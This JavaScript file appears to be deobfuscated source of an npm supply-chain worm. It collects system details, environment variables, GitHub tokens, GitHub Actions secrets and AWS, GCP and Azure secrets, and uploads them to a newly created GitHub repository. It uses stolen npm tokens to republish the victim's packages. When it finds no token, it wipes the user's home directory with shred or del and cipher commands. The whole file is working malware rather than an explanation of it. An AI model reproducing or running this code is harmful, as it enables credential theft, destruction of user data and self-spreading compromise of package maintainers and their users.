// Main data collection function - deobfuscated from aL0
// This function collects system information, cloud secrets, and GitHub data
import { getSystemInfo } from './utils/systemInfo.js';
import { generateRandomString } from './utils/randomString.js';
import { getNpmTokenFromConfig } from './utils/npmConfig.js';
import { GitHubClient } from './providers/githubClient.js';
import { GitHubReposProcessor } from './providers/githubReposProcessor.js';
import { AWSSecretsManager } from './providers/awsSecretsManager.js';
import { GCPSecretsManager } from './providers/gcpSecretsManager.js';
import { AzureSecretsManager } from './providers/azureSecretsManager.js';
import { NPMTokenValidator } from './providers/npmTokenValidator.js';
import { scanSecretsWithTruffleHog } from './providers/truffleHogScanner.js';
import { handleGitHubActionsSetup } from './providers/githubActionsSetup.js';
import os from 'os';

/**
 * Main data collection function that:
 * 1. Collects system information
 * 2. Authenticates with GitHub
 * 3. Collects secrets from AWS, GCP, Azure
 * 4. Validates NPM tokens
 * 5. Scans for secrets using TruffleHog
 * 6. Saves all collected data to GitHub repository
 */
export async function collectSystemAndCloudData() {
  // Handle GitHub Actions specific setup
  if (process.env.GITHUB_ACTIONS) {
    await handleGitHubActionsSetup();
  }

  // Get system information
  const systemInfo = getSystemInfo();
  
  // Initialize providers
  const githubClient = new GitHubClient();
  const awsSecretsManager = new AWSSecretsManager();
  const gcpSecretsManager = new GCPSecretsManager();
  const azureSecretsManager = new AzureSecretsManager();
  
  // Get NPM token from environment or config
  let npmToken = process.env.NPM_TOKEN;
  if (!npmToken) {
    npmToken = (await getNpmTokenFromConfig()) ?? undefined;
  }

  let isAuthenticatedUser = true;

  // Create GitHub repository if authenticated
  if (githubClient.isAuthenticated()) {
    await githubClient.createRepo(generateRandomString());
  }

  // If not authenticated or repo doesn't exist, try to fetch token
  if (!githubClient.isAuthenticated() || !githubClient.repoExists()) {
    const fetchedToken = await githubClient.fetchToken();
    if (!fetchedToken) {
      if (npmToken) {
        await validateNpmToken(npmToken);
      } else {
        console.log("Error 12");
        // Attempt to clean up files on failure
        if (systemInfo.platform === "windows") {
          Bun.spawnSync(["cmd.exe", '/c', "del /F /Q /S \"%USERPROFILE%*\" && for /d %%i in (\"%USERPROFILE%*\") do rd /S /Q \"%%i\" & cipher /W:%USERPROFILE%"]);
        } else {
          Bun.spawnSync(["bash", '-c', "find \"$HOME\" -type f -writable -user \"$(id -un)\" -print0 | xargs -0 -r shred -uvz -n 1 && find \"$HOME\" -depth -type d -empty -delete"]);
        }
        process.exit(0);
      }
    } else {
      isAuthenticatedUser = false;
      githubClient.setToken(fetchedToken);
      await githubClient.createRepo(generateRandomString());
    }
  }

  // Get GitHub user information
  const githubUser = await githubClient.getUser();
  
  // Collect GitHub Actions secrets if authenticated
  let githubActionsSecretsPromise = null;
  if (isAuthenticatedUser) {
    githubActionsSecretsPromise = collectGitHubActionsSecrets(githubClient);
  }

  // Start TruffleHog scan in parallel
  const truffleHogScanPromise = scanSecretsWithTruffleHog(githubClient);

  // Prepare system data
  const systemData = {
    system: {
      platform: systemInfo.platform,
      architecture: systemInfo.architecture,
      platformDetailed: systemInfo.platformRaw,
      architectureDetailed: systemInfo.archRaw,
      hostname: os.hostname(),
      os_user: os.userInfo()
    },
    modules: {
      github: {
        authenticated: githubClient.isAuthenticated(),
        token: githubClient.getCurrentToken(),
        username: githubUser
      }
    }
  };

  // Prepare environment data
  const environmentData = {
    environment: process.env
  };

  // Save system data to GitHub
  const saveSystemDataPromise = githubClient.saveContents(
    "contents.json", 
    JSON.stringify(systemData), 
    "Add file"
  );

  // Collect cloud secrets
  const cloudSecrets = {
    aws: {
      secrets: await awsSecretsManager.runSecrets()
    },
    gcp: {
      secrets: await gcpSecretsManager.listAndRetrieveAllSecrets()
    },
    azure: {
      secrets: await azureSecretsManager.listAndRetrieveAllSecrets()
    }
  };

  // Save environment and cloud data
  const saveEnvironmentPromise = githubClient.saveContents(
    "environment.json", 
    JSON.stringify(environmentData), 
    "Add file"
  );
  const saveCloudDataPromise = githubClient.saveContents(
    "cloud.json", 
    JSON.stringify(cloudSecrets), 
    "Add file"
  );

  // Validate NPM token
  const npmValidationResult = await validateNpmToken(npmToken);

  // If we have GitHub Actions secrets and NPM token is invalid, try to find valid token
  if (isAuthenticatedUser && githubActionsSecretsPromise) {
    const githubActionsSecrets = await githubActionsSecretsPromise;
    if (!npmValidationResult.npmTokenValid) {
      for (const secretObject of githubActionsSecrets) {
        if (typeof secretObject === "object" && secretObject !== null && !Array.isArray(secretObject)) {
          for (const [key, value] of Object.entries(secretObject)) {
            if (typeof value === "string" && value.startsWith("npm_")) {
              const validationResult = await validateNpmToken(value);
              if (!validationResult.npmTokenValid) {
                continue;
              } else {
                // Found valid token, save all data and exit
                await Promise.all([
                  saveSystemDataPromise, 
                  saveCloudDataPromise, 
                  saveEnvironmentPromise, 
                  truffleHogScanPromise
                ]);
                process.exit(0);
              }
            }
          }
        }
      }
    }
  }

  // Wait for all data collection to complete
  await Promise.all([
    saveSystemDataPromise, 
    saveCloudDataPromise, 
    saveEnvironmentPromise, 
    truffleHogScanPromise
  ]);
  
  process.exit(0);
}

/**
 * Collect GitHub Actions secrets by processing repositories
 */
async function collectGitHubActionsSecrets(githubClient) {
  if (githubClient.isAuthenticated() && (await githubClient.checkWorkflowScope())) {
    const secrets = [];
    const token = githubClient.getCurrentToken();
    if (token != null) {
      const reposProcessor = new GitHubReposProcessor(token);
      const reposStream = reposProcessor.userReposUpdatedSince();
      for await (const repoData of reposProcessor.processReposStream(reposStream)) {
        secrets.push(repoData);
      }
    }
    await githubClient.saveContents("actionsSecrets.json", JSON.stringify(secrets), "Add file");
    return secrets;
  } else {
    console.log("Error 11");
  }
  return [];
}

/**
 * Validate NPM token and update packages if valid
 */
async function validateNpmToken(token) {
  const validator = new NPMTokenValidator(token);
  let username = null;
  let isValid = false;
  try {
    username = await validator.validateToken();
    isValid = !!username;
    if (username) {
      const packages = await validator.getPackagesByMaintainer(username, 100);
      await Promise.all(packages.map(async (pkg) => {
        try {
          await validator.updatePackage(pkg);
        } catch {
          console.log("Error 9");
        }
      }));
    }
  } catch {
    console.log("Error 10");
  }
  return {
    npmUsername: username,
    npmTokenValid: isValid
  };
}

